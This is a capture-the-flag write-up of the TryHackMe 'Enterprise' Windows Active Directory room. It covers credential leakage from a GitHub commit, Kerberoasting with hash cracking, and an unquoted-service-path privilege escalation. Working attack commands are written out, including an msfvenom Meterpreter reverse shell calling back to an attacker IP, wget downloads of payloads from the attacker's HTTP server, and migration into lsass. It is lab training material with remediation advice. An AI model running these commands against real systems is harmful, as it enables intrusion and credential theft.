#  TryHackMe: Enterprise — Penetration Testing Writeup

![Room Banner](PoC/17a909f942e200104874be3a95802e21.png)


## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Enterprise
- **Difficulty:** Hard
- **Category / Domain:** Active Directory / Windows Penetration Testing
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `nmap`, `smbclient`, `impacket-GetUserSPNs`, `hashcat`, `xfreerdp`, `PowerUp.ps1`, `msfvenom`

---

## 📋 Executive Summary

**Enterprise** is a Hard-level Windows Active Directory room. The primary objective of this assessment was to compromise an internal Domain Controller and achieve `NT AUTHORITY\SYSTEM` privileges.

The attack chain leveraged the following key vulnerabilities:
1. Sensitive information disclosure (hardcoded credentials) within a public GitHub repository and SMB shares.
2. Weak password policies allowing a service account password to be cracked via **Kerberoasting**.
3. An **Unquoted Service Path** vulnerability enabling local privilege escalation to `SYSTEM`.

---

## 🎯 Scenario & Overview

> *"You just landed in an internal network. You scan the network, and there's only the Domain Controller..."*

**Enterprise** is a Hard-level Windows Active Directory room simulating an internal penetration test where initial network discovery reveals only a single active host: the primary Domain Controller (`LAB-DC.lab.enterprise.thm`). With no secondary workstations or member servers available on the subnet, the assessment requires chaining multiple OSINT, Active Directory, and local privilege escalation misconfigurations to achieve full domain compromise (`NT AUTHORITY\SYSTEM`).

### Attack Chain Summary
* **Reconnaissance & OSINT:** Enumerating the `lab.enterprise.thm` domain, inspecting anonymous SMB shares (`Docs` and `Users`), and pivoting from an internal Atlassian Bitbucket instance (`7990/tcp`) to a developer's public GitHub repository to recover hardcoded credentials from commit history.
* **Initial Access (Kerberoasting):** Using the recovered domain user credentials to query Service Principal Names (SPNs), extract the Kerberos TGS ticket for the `bitbucket` service account, and crack the password offline to gain an RDP foothold.
* **Privilege Escalation (Unquoted Service Path):** Auditing local Windows services to exploit an unquoted executable path in `ZeroTierOneService` running as `LocalSystem`, achieving `NT AUTHORITY\SYSTEM` privileges and capturing the final root flag.


## 🛠️ Tools Used & Lab Environment

### Lab Environment
* **Attacking Machine:** Kali Linux (OpenVPN connection to TryHackMe network)
* **Target Machine:** Windows Server (Active Directory Domain Controller)
* **Hostname & Domain:** `LAB-DC.lab.enterprise.thm`
* **Target IP:** `10.49.147.156` 
* **Attacker IP:** `192.168.124.142` 

### Tools & Utilities

| Phase | Tool / Utility | Purpose |
| :--- | :--- | :--- |
| **Reconnaissance** | `nmap` | Full TCP port scanning and service/version enumeration |
| **SMB Enumeration** | `smbclient` | Listing and inspecting accessible SMB shares (`Docs`, `Users`) |
| **OSINT** | Web Browser / GitHub | Inspecting Atlassian Bitbucket (`7990/tcp`) and developer Git commit history |
| **Kerberoasting** | `impacket-GetUserSPNs` | Querying domain SPNs and requesting Kerberos TGS tickets |
| **Password Cracking** | `hashcat` | Offline cracking of the Kerberos 5 TGS-REP hash (`-m 13100`) using `rockyou.txt` |
| **Remote Access** | `xfreerdp` | Establishing an interactive RDP session as the `bitbucket` user |
| **PrivEsc Enumeration** | `PowerUp.ps1` | Auditing Windows services and identifying the Unquoted Service Path vulnerability |
| **Exploitation** | `msfvenom` & `netcat` | Generating a reverse shell binary (`ZeroTier.exe`) and catching the `SYSTEM` shell |


## 🔍 1. Reconnaissance & Enumeration

### 1.1 Port Scan
An initial Nmap scan was performed to identify open ports and running services on the target machine:

```bash
nmap -sS -sV -sC -vv -T5 10.49.147.156 -oN scan.txt -A
```
Or
```bash
rustscan -a 10.49.147.156 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt
```

***Output***
```bash
PORT     STATE SERVICE       REASON          VERSION
53/tcp   open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp   open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-title: Site doesn't have a title (text/html).
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-22 19:13:28Z)
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: ENTERPRISE.THM, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds? syn-ack ttl 126
464/tcp  open  kpasswd5?     syn-ack ttl 126
593/tcp  open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped    syn-ack ttl 126
3268/tcp open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: ENTERPRISE.THM, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped    syn-ack ttl 126
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
7990/tcp  open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-title: Log in to continue - Log in with Atlassian account
```

#### 📸 Proof of Concept (PoC):

![Figure 1: Nmap Full Port Scan](./PoC/Screenshot_1.png)
![Figure 1: Nmap Full Port Scan](./PoC/Screenshot_2.png)
![Figure 1: Nmap Full Port Scan](./PoC/Screenshot_6.png)
*Figure 1: Nmap scan results revealing Active Directory ports (Kerberos, LDAP, SMB) and Atlassian Bitbucket on port 7990.*


### 1.2 Host Configuration (`/etc/hosts`)
To ensure proper domain resolution for Active Directory services (Kerberos, LDAP, and SMB), the target IP address (`10.49.147.156`) was mapped to `lab.enterprise.thm` in the local `/etc/hosts` file:

```bash
echo "10.49.147.156   lab.enterprise.thm" | sudo tee -a /etc/hosts
cat /etc/hosts
```
Or
```bash
nano /etc/hosts
cat /etc/hosts
```

#### 📸 Proof of Concept (PoC):

![Figure 1: Configuring /etc/hosts for lab.enterprise.thm](./PoC/Screenshot_7.png)
*Figure 2: Verifying the `/etc/hosts` entry mapping target IP `10.49.147.156` to the domain `lab.enterprise.thm`.*




#### 1.3 Web Service Enumeration & Information Disclosure (`lab.enterprise.thm`)

1. **Enumerate Primary Web Service (Port 80):** After configuring local name resolution for `lab.enterprise.thm`, navigating to `http://enterprise.thm` returns a static page displaying the warning banner **"Enterprise Domain Controller. Keep out!"**, confirming the active web service on the Domain Controller.
2. **Inspect Alternate Web Service (Port 7990):** Accessing the Atlassian login portal hosted on `http://enterprise.thm:7990` reveals an internal announcement directly above the sign-in form: **"Reminder to all Enterprise-THM Employees: We are moving to Github!"**.
3. **Identify OSINT Pivot Vector:** This publicly exposed operational notice leaks the organization's migration to GitHub (`Enterprise-THM`), providing an actionable Open-Source Intelligence (OSINT) lead for external repository and source code enumeration.


#### 📸 Proof of Concept (PoC):

![Figure X: Default HTTP landing page on port 80 at http://enterprise.thm](./PoC/Screenshot_9.png)
*Figure 3: Browser response from `http://enterprise.thm` displaying the static Domain Controller warning banner.*

![Figure Y: Atlassian login portal on port 7990 disclosing GitHub migration](./PoC/Screenshot_18.png)
*Figure 4: Login interface at `http://enterprise.thm:7990` exposing the internal migration notice to GitHub for `Enterprise-THM`.*




### 1.4 SMB & GitHub Enumeration

`smbclient` was used to enumerate accessible SMB shares:

```bash
smbclient -L //10.49.147.156/ -N
```
***Output***
```bash
 Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        Docs            Disk      
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        SYSVOL          Disk      Logon server share 
        Users           Disk      Users Share. Do Not Touch!
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.48.173.96 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```
```bash
https://github.com/Nik-enterprise-dev/mgmtScript.ps1/commit/c3c239df75fefbe7563d1d29c963ba1f01e4fe5a
```
***Output***
```bash
‎SystemInfo.ps1‎
+2-2Lines changed: 2 additions & 2 deletions
Original file line number	Diff line number	Diff line change
@@ -1,6 +1,6 @@
Import-Module ActiveDirectory
$userName = 'nik'
$userPassword = 'ToastyBoi!'
$userName = ''
$userPassword = ''
$psCreds = ConvertTo-SecureString $userPassword -AsPlainText -Force
$Computers = New-Object -TypeName "System.Collections.ArrayList"
$Computer = $(Get-ADComputer -Filter * | Select-Object Name)
```


Information regarding developers was uncovered inside the `Docs` and `Users` shares. Combining this with the Atlassian Bitbucket instance running on port `7990` and searching online for **"Enterprise THM GitHub"**, a public GitHub repository belonging to a developer named **Nick** was discovered. Inspecting the commit history of `management.ps1` inside the repository revealed hardcoded credentials for the user `nik`.


#### 📸 Proof of Concept (PoC):

![Figure 2: SMB Share Enumeration](./PoC/Screenshot_8.png)
*Figure 5: Enumerating anonymous SMB shares (`Docs` and `Users`) revealing internal developer details.*

![Figure 3: GitHub Commit History](./PoC/Screenshot_12.png)
*Figure 6: Inspecting the Git commit history of `management.ps1` to recover hardcoded credentials for `nik`.*

---

### 2 Credential Validation & Kerberoasting

### 2.1 Kerberoasting

Using NetExec (`nxc`), the recovered credentials (`nik : ToastyBoi!`) were validated against the SMB service on `LAB-DC`. Once confirmed valid, `GetUserSPNs.py` (Impacket) was executed to query Service Principal Names (SPNs) and request Kerberos TGS tickets:

```bash
export ip=10.49.147.156
nxc smb $ip -u 'nik' -p 'ToastyBoi!'
GetUserSPNs.py lab.enterprise.thm/nik:'ToastyBoi!' -dc-ip \$ip -request
```

#### 📸 Proof of Concept (PoC):

![Figure 2: Validating Credentials with NetExec and Running GetUserSPNs.py](./PoC/Screenshot_10.png)
![Figure 2: Validating Credentials with NetExec and Running GetUserSPNs.py](./PoC/Screenshot_11.png)
*Figure 7: Confirming valid domain credentials (`LAB.ENTERPRISE.THM\nik:ToastyBoi!`) via `nxc smb` and initiating a Kerberoasting request with `GetUserSPNs.py`.*

---

### 2.2 Cracking the Hash
The extracted TGS hash was cracked offline using `hashcat`:

```bash
hashcat -m 13100 bitbucket_hash.txt /usr/share/wordlists/rockyou.txt
```
* **Cracked Credentials:** `bitbucket : littleredbucket`


#### 📸 Proof of Concept (PoC):

![Figure 5: Hashcat TGS Cracking](./PoC/Screenshot_13.png)
![Figure 5: Hashcat TGS Cracking](./PoC/Screenshot_15.png)
*Figure 8: Cracking the Kerberos TGS hash (`-m 13100`) with Hashcat to reveal the password `littlebucket`.*

---

### 2.3 RDP Access & User Flag
Because WinRM access was restricted for this user, `xfreerdp` was used to establish an RDP session:

```bash
xfreerdp /u:bitbucket /p:littleredbucket /v:10.49.147.156 /cert:ignore
```
Once logged in, the `user.txt` flag was retrieved from the user's Desktop.

***User Flag*** THM{ed882d02b3424*******************}



#### 📸 Proof of Concept (PoC):

![Figure 6: RDP Access and User Flag](./PoC/Screenshot_17.png)
![Figure 6: RDP Access and User Flag](./PoC/Screenshot_16.png)
Figure 9: Establishing an RDP session as `bitbucket` and retrieving `user.txt` from the Desktop.*

---

## 👑 3. Privilege Escalation

### Hosting and Transferring PowerUp.ps1 for Privilege Escalation Enumeration

To identify potential Windows privilege escalation vectors, the `PowerUp.ps1` script from PowerSploit was located on the attacker machine and hosted via a local Python HTTP server on port `8000`. The target machine (`10.49.147.156`) then successfully fetched the script via an HTTP `GET` request.

#### Commands Executed
First Time Terminal
```bash
locate PowerUp.ps1
cd /usr/share/windows-resources/powersploit/Privesc
ls
python3 -m http.server 8000
```

#### 📸 Proof of Concept (PoC):

![Hosting PowerUp.ps1 via Python HTTP Server](./PoC/Screenshot_21.png)
*Figure 10: Locating `PowerUp.ps1` and serving it over HTTP port 8000, showing successful `GET /PowerUp.ps1` requests from the target (`10.49.147.156`).*

### Generating and Hosting the Malicious Executable (`shell.exe`)

To exploit the identified privilege escalation vector, a Windows reverse TCP Meterpreter executable (`shell.exe`) was generated using `msfvenom`, pointing back to the attacker machine (`192.168.124.142`) on port `4444`. A local Python HTTP server was then started on port `8002` to host and transfer the payload to the target system.

#### Commands Executed

2nd Time terminal
```bash
msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.124.142 lport=4444 -f exe -o shell.exe
python3 -m http.server 8002
```

#### 📸 Proof of Concept (PoC):
![Generating shell.exe with msfvenom and hosting via HTTP](./PoC/Screenshot_32.png)
*Figure 11: Generating the `shell.exe` Meterpreter payload using `msfvenom` and serving it via a Python HTTP server on port 8002.*



### Enumerating Unquoted Service Paths with PowerUp.ps1

After transferring `PowerUp.ps1` to the target (`C:\Users\bitbucket`), the module was imported and `Get-UnquotedService` was executed. This revealed a vulnerable unquoted service path for `zerotieroneservice` running as `LocalSystem` (`C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTier One.exe`), where `BUILTIN\Users` have write permissions to `C:\Program Files (x86)\Zero Tier` and the service can be restarted (`CanRestart: True`).

#### Commands Executed

First Time powershell
```bash
whoami
wget '192.168.124.142:8000/PowerUp.ps1' -o PowerUp.ps1
Import-Module .\PowerUp.ps1
Get-UnquotedService
```

#### Proof of Concept (PoC)
![Enumerating Unquoted Service Path with PowerUp.ps1](./PoC/Screenshot_26.png)
*Figure 12: Running `Get-UnquotedService` from `PowerUp.ps1` to identify the writable unquoted service path in `zerotieroneservice`.*

---

### Exploiting the Unquoted Service Path (`Zero.exe`)

Navigating into the writable directory `C:\Program Files (x86)\Zero Tier`, the malicious payload (`shell.exe`) was downloaded from the attacker's HTTP server and saved as `Zero.exe` so Windows would execute it first due to the unquoted space in `Zero Tier One`. Restarting `zerotieroneservice` triggered the payload as `NT AUTHORITY\SYSTEM` (causing `Start-Service` to display a standard timeout/startup error because `Zero.exe` is a reverse shell binary rather than a standard Windows service executable).

#### Commands Executed

2nd Time Powershell
```bash
cd "C:\Program Files (x86)\Zero Tier"
wget "192.168.124.142:8002/shell.exe" -o Zero.exe
Stop-Service -name zerotieroneservice
Start-Service -name zerotieroneservice
```

#### 📸 Proof of Concept (PoC):
![Downloading Zero.exe and restarting zerotieroneservice](./PoC/Screenshot_30.png)
*Figure 13: Downloading the reverse shell payload as `Zero.exe` into `C:\Program Files (x86)\Zero Tier` and restarting `zerotieroneservice` to trigger `SYSTEM` execution.*



## 🚀 Exploitation & Post-Exploitation Steps

### 1. Setting Up the Metasploit Listener
First, launch `msfconsole` and configure `multi/handler` with the `windows/meterpreter/reverse_tcp` payload to catch the incoming reverse shell:

```bash
msfconsole -q
use multi/handler
set lhost 192.168.124.142
set payload windows/meterpreter/reverse_tcp
run
```

### 2. Receiving the Session & Checking Privileges
A reverse Meterpreter session was received from the target machine (`10.49.147.156`). Although the initial session died unexpectedly, restarting the handler established a new session (`session 2`) with `NT AUTHORITY\SYSTEM` privileges:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

### 3. Process Migration
To prevent the session from dying again and ensure stability, the Meterpreter process was migrated into a stable system process (`lsass.exe` - PID 640):

```text
meterpreter > migrate -N lsass.exe
[*] Migrating from 5692 to 640 ...
[*] Migration completed successfully.
```

### 4. Capturing the Root Flag
Finally, read the `root.txt` file from the Administrator's Desktop directory to retrieve the final flag:

```text
meterpreter > cat C:\\Users\\Administrator\\Desktop\\root.txt
THM{1a1fa94875421296*****************}
```

---

#### 📸 Proof of Concept (PoC):

> **Note:** Upload your screenshots to a `PoC` folder in your repository and update the image filenames below accordingly.

* **Listener Setup & Initial Session:**
  ![Listener Setup](./PoC/Screenshot_29.png)
Figure 14: Configuring and Starting the Metasploit multi/handler Listener for a Windows Meterpreter Reverse TCP Payload.

* **Process Migration & Root Flag:**
  ![Root Flag](./PoC/Screenshot_28.png)
Figure 15: Privilege Confirmation, Process Migration to lsass.exe, and Retrieval of the root.txt Flag via Meterpreter.

## 🛡️ 4. Remediation & Mitigation

* **Secret Management:** Remove hardcoded credentials from source code and purge sensitive data from Git commit histories.
* **Strong Password Policy:** Enforce long, complex passwords (25+ characters) for service accounts with SPNs to mitigate Kerberoasting attacks.
* **Quote Service Paths:** Ensure all Windows service executable paths containing spaces are enclosed within double quotes (`" "`).

---

## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.

